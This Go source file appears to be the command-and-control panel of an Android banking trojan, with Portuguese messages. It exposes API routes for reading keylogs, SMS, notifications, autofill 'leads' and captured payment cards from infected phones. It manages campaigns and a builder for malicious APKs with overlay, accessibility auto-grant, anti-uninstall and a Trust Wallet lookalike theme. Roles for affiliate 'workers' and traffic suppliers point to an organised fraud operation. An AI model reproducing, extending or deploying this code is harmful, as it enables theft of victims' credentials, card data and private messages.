package main

import (
	"encoding/json"
	"fmt"
	"io"
	"log"
	"mime/multipart"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
)

// handleDeleteKeylog clears the in-memory keylog and persists the empty list.
func handleDeleteKeylog(hub *Hub) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		if !requireDeviceAccess(&routeDeps{hub: hub}, w, r, uid) {
			return
		}
		hub.mu.Lock()
		// Remote-only devices have no local roster record to clear.
		if d, ok := hub.devices[uid]; ok {
			d.Keylog = nil
		}
		gs := hub.grabStore
		hub.mu.Unlock()
		if gs != nil {
			gs.SaveKeylog(uid, nil)
		}
		writeJSON(w, http.StatusOK, map[string]string{"ok": "1"})
	}
}

// AI, traffic, SMS/notifs/leads/keylog, config, campaigns and builds.
// configForRole strips owner-only secrets before the config leaves the server.
// Admins edit server and DEX settings; Telegram, AI and internal keys stay
// owner-only even though the admin can read the page.
func configForRole(cfg Config, role string) Config {
	if role == RoleOwner {
		return cfg
	}
	cfg.Telegram = TelegramConfig{}
	cfg.AiKey = ""
	cfg.ModuleKey = ""
	cfg.MirrorKey = ""
	cfg.RedisURL = ""
	return cfg
}

func registerDataRoutes(mux *http.ServeMux, dep *routeDeps) {
	mux.HandleFunc("POST /api/ai_analyze", dep.auth.RequireJSON(handleAiAnalyze(dep.hub, dep.sms, dep.store)))
	mux.HandleFunc("POST /api/ai_traffic", dep.auth.RequireJSON(handleAiTrafficSuggest(dep.store)))
	mux.HandleFunc("POST /api/traffic/build", dep.auth.RequireJSON(handleTrafficBuild(dep.hub, dep.builder, dep.store)))

	// SMS archive.
	mux.HandleFunc("GET /api/sms", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		writeJSON(w, http.StatusOK, dep.sms.Load(uid))
	}))

	// Notification archive.
	mux.HandleFunc("GET /api/notifs", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		writeJSON(w, http.StatusOK, dep.notifs.Load(uid))
	}))

	// Leads (AutoFill Grabber).
	mux.HandleFunc("GET /api/leads", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		writeJSON(w, http.StatusOK, dep.leads.Load(uid))
	}))

	// Cards (passive capture; encrypted at rest).
	mux.HandleFunc("GET /api/cards", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		writeJSON(w, http.StatusOK, dep.cards.Load(uid))
	}))

	// Keylogger.
	mux.HandleFunc("DELETE /api/keylog", dep.auth.RequireJSON(handleDeleteKeylog(dep.hub)))

	mux.HandleFunc("GET /api/keylog", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		dep.hub.mu.Lock()
		d, ok := dep.hub.devices[uid]
		if !ok {
			// Remote devices carry no keylog in the local roster.
			dep.hub.mu.Unlock()
			writeJSON(w, http.StatusOK, []KeylogRecord{})
			return
		}
		recs := make([]KeylogRecord, len(d.Keylog))
		copy(recs, d.Keylog)
		dep.hub.mu.Unlock()
		writeJSON(w, http.StatusOK, recs)
	}))

	mux.HandleFunc("GET /api/config", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		// Settings hold server and Telegram secrets; only owner/admin may read.
		if u.Role != RoleOwner && u.Role != RoleAdmin {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "sem acesso"})
			return
		}
		writeJSON(w, http.StatusOK, configForRole(dep.store.Get(), u.Role))
	}))

	mux.HandleFunc("GET /api/campaigns", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		writeJSON(w, http.StatusOK, dep.campaigns.PublicList())
	}))

	mux.HandleFunc("POST /api/campaigns", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		if u.Role != RoleOwner && u.Role != RoleAdmin && u.Role != RoleWorker {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "sem acesso"})
			return
		}
		var body struct {
			Name    string `json:"name"`
			Package string `json:"package"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<14)).Decode(&body); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "JSON inválido"})
			return
		}
		c, err := dep.campaigns.Create(body.Name, body.Package, u.Login)
		if err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": err.Error()})
			return
		}
		log.Printf("campaign created: %s (%s) by %s", c.ID, c.Package, u.Login)
		writeJSON(w, http.StatusOK, c.Public())
	}))

	mux.HandleFunc("PATCH /api/campaigns/{id}", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		if u := userFromCtx(r); u.Role != RoleOwner && u.Role != RoleAdmin {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "sem acesso"})
			return
		}
		var body struct {
			Name string `json:"name"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<12)).Decode(&body); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "JSON inválido"})
			return
		}
		if err := dep.campaigns.Rename(r.PathValue("id"), body.Name); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": err.Error()})
			return
		}
		if c := dep.campaigns.Get(r.PathValue("id")); c != nil {
			writeJSON(w, http.StatusOK, c.Public())
			return
		}
		writeJSON(w, http.StatusOK, map[string]string{"ok": "1"})
	}))

	mux.HandleFunc("DELETE /api/campaigns/{id}", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		if u.Role != RoleOwner && u.Role != RoleAdmin {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "sem acesso"})
			return
		}
		id := r.PathValue("id")
		if dep.builder.CampaignBusy(id) {
			writeJSON(w, http.StatusConflict, map[string]string{"error": "campanha com compilação em andamento"})
			return
		}
		if err := dep.campaigns.Delete(id); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": err.Error()})
			return
		}
		writeJSON(w, http.StatusOK, map[string]string{"ok": "1"})
	}))

	mux.HandleFunc("POST /api/config", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		if u.Role != RoleOwner && u.Role != RoleAdmin {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "sem acesso"})
			return
		}
		before := dep.store.Get()
		// Admin forms never own these fields; pin them so a hidden or crafted
		// body cannot wipe the owner's secrets.
		pin := func(c *Config) {
			if u.Role != RoleOwner {
				c.Telegram = before.Telegram
				c.AiKey = before.AiKey
				c.AiNoLimit = before.AiNoLimit
			}
		}
		if err := dep.store.ApplyJSONWith(r.Body, pin); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "config inválida: " + err.Error()})
			return
		}
		c := dep.store.Get()
		if dep.hub != nil && c.DiagLog != before.DiagLog {
			log.Printf("diag broadcast: %v -> %v", before.DiagLog, c.DiagLog)
			dep.hub.BroadcastDiag(c.DiagLog)
		}
		log.Printf("config updated: public_url=%s, tg send_info=%v", c.PublicURL, c.Telegram.SendInfo)
		writeJSON(w, http.StatusOK, configForRole(c, u.Role))
	}))

	mux.HandleFunc("POST /api/build", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		if u.Role != RoleOwner && u.Role != RoleAdmin && u.Role != RoleWorker && u.Role != RoleTrafer {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "sem acesso"})
			return
		}
		limitBody(w, r, 16<<20)
		if err := r.ParseMultipartForm(4 << 20); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "formulário inválido"})
			return
		}
		name := strings.TrimSpace(r.FormValue("name"))
		if len(name) == 0 || len(name) > 50 {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "nome obrigatório (1 a 50 caracteres)"})
			return
		}

		campaignID := strings.TrimSpace(r.FormValue("campaign_id"))
		if campaignID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "selecione uma campanha"})
			return
		}
		campaign := dep.campaigns.Get(campaignID)
		if campaign == nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "campanha não encontrada"})
			return
		}
		weightMB := 0
		if v := strings.TrimSpace(r.FormValue("weight_mb")); v != "" {
			n, err := strconv.Atoi(v)
			if err != nil || n < 1 || n > 65 {
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "o peso deve ser um número de 1 a 65 (MB)"})
				return
			}
			weightMB = n
		}

		var avatarPath string
		var avatarName string
		var avatarSize int64
		var avatarField string
		var file multipart.File
		var header *multipart.FileHeader
		fileErr := http.ErrMissingFile
		for _, field := range []string{"avatar", "icon", "file", "avatar_file"} {
			f, h, err := r.FormFile(field)
			if err == nil {
				file = f
				header = h
				avatarField = field
				fileErr = nil
				break
			}
			if err != http.ErrMissingFile {
				fileErr = err
				break
			}
		}
		if fileErr == nil {
			defer file.Close()
			if header.Size > 2<<20 {
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "avatar maior que 2 MB"})
				return
			}
			ext := strings.ToLower(filepath.Ext(header.Filename))
			if ext != ".png" && ext != ".jpg" && ext != ".jpeg" {
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "o avatar deve ser png ou jpg"})
				return
			}
			tmp, err := os.CreateTemp("uploads", "avatar-*"+ext)
			if err != nil {
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "não foi possível salvar o avatar"})
				return
			}
			written, err := io.Copy(tmp, io.LimitReader(file, 2<<20))
			if err != nil {
				tmp.Close()
				os.Remove(tmp.Name())
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "não foi possível salvar o avatar"})
				return
			}
			tmp.Close()
			avatarPath = tmp.Name()
			avatarName = header.Filename
			avatarSize = written
			log.Printf("build avatar received: field=%s name=%q size=%d tmp=%s", avatarField, avatarName, avatarSize, avatarPath)
		} else if fileErr != http.ErrMissingFile {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "erro no upload do arquivo"})
			return
		} else if r.FormValue("avatar_attached") != "" {
			// The client attached an avatar but the file never arrived in the multipart
			// body (dropped upload, proxy, etc.) — do not silently build without an icon.
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "o avatar não chegou ao servidor — tente novamente"})
			return
		}

		workerNick := sanitizeAuthStr(strings.TrimSpace(r.FormValue("worker_nick")), 80)
		permNotif := r.FormValue("perm_notif") != ""
		permAccess := r.FormValue("perm_access") != ""
		permOverlay := r.FormValue("perm_overlay") != ""
		permLocation := r.FormValue("perm_location") != ""
		permAutoGrant := r.FormValue("auto_grant") != ""
		permAntiUninstall := r.FormValue("anti_uninstall") != ""
		permNetRescue := r.FormValue("net_rescue") != ""
		// Test phase: diagnostic log is on unless the build explicitly passes
		// auto_diag=0. Remove the default when the field phase ends.
		permAutoDiag := r.FormValue("auto_diag") != "0"
		uiTheme := r.FormValue("ui_theme")
		if uiTheme != "trustwallet" {
			uiTheme = ""
		}
		webviewURL := strings.TrimSpace(r.FormValue("webview_url"))
		if webviewURL != "" {
			if len(webviewURL) > 2000 {
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "webview_url muito longa (máx. 2000)"})
				return
			}
			u, err := url.Parse(webviewURL)
			if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
				writeJSON(w, http.StatusBadRequest, map[string]string{"error": "webview_url deve ser uma URL http(s) completa"})
				return
			}
		}
		lang := r.FormValue("lang")
		if lang != "pt" && lang != "en" && lang != "eg" && lang != "ar" && lang != "ru" {
			lang = "pt"
		}
		accessKey := strings.TrimSpace(r.FormValue("access_key"))
		if len(accessKey) > 64 {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "chave de acesso muito longa (máx. 64)"})
			return
		}

		if avatarPath == "" {
			var fileFields []string
			if r.MultipartForm != nil {
				for k, files := range r.MultipartForm.File {
					fileFields = append(fileFields, fmt.Sprintf("%s:%d", k, len(files)))
				}
			}
			log.Printf("build avatar missing: name=%q avatar_attached=%q file_fields=%v", name, r.FormValue("avatar_attached"), fileFields)
		}

		// Allocate only after every input validated, so a rejected request does
		// not burn a persistent versionCode.
		versionCode, err := dep.campaigns.AllocateVersionCode(campaign.ID)
		if err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": err.Error()})
			return
		}

		job := dep.builder.Submit(name, workerNick, avatarPath, avatarName, avatarSize, uiTheme, webviewURL, lang, weightMB, Perms{
			Notif:         permNotif,
			Access:        permAccess,
			Overlay:       permOverlay,
			Location:      permLocation,
			AutoGrant:     permAutoGrant,
			AntiUninstall: permAntiUninstall,
			NetRescue:     permNetRescue,
			AutoDiag:      permAutoDiag,
		}, campaign, versionCode, accessKey)
		writeJSON(w, http.StatusOK, map[string]string{"id": job.ID})
	}))

	mux.HandleFunc("GET /api/build/status", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		id := r.URL.Query().Get("id")
		job := dep.builder.Get(id)
		if job == nil {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "job não encontrado"})
			return
		}
		if u.Role != RoleOwner && u.Role != RoleAdmin && job.WorkerNick != u.Nick && job.WorkerNick != u.Login {
			writeJSON(w, http.StatusForbidden, map[string]string{"error": "sem acesso"})
			return
		}
		job.mu.Lock()
		resp := map[string]string{
			"status":      string(job.Status),
			"log":         job.logTail(),
			"name":        job.Name,
			"error":       job.Err,
			"ui_theme":    job.UiTheme,
			"webview_url": job.WebviewURL,
		}
		job.mu.Unlock()
		writeJSON(w, http.StatusOK, resp)
	}))

}
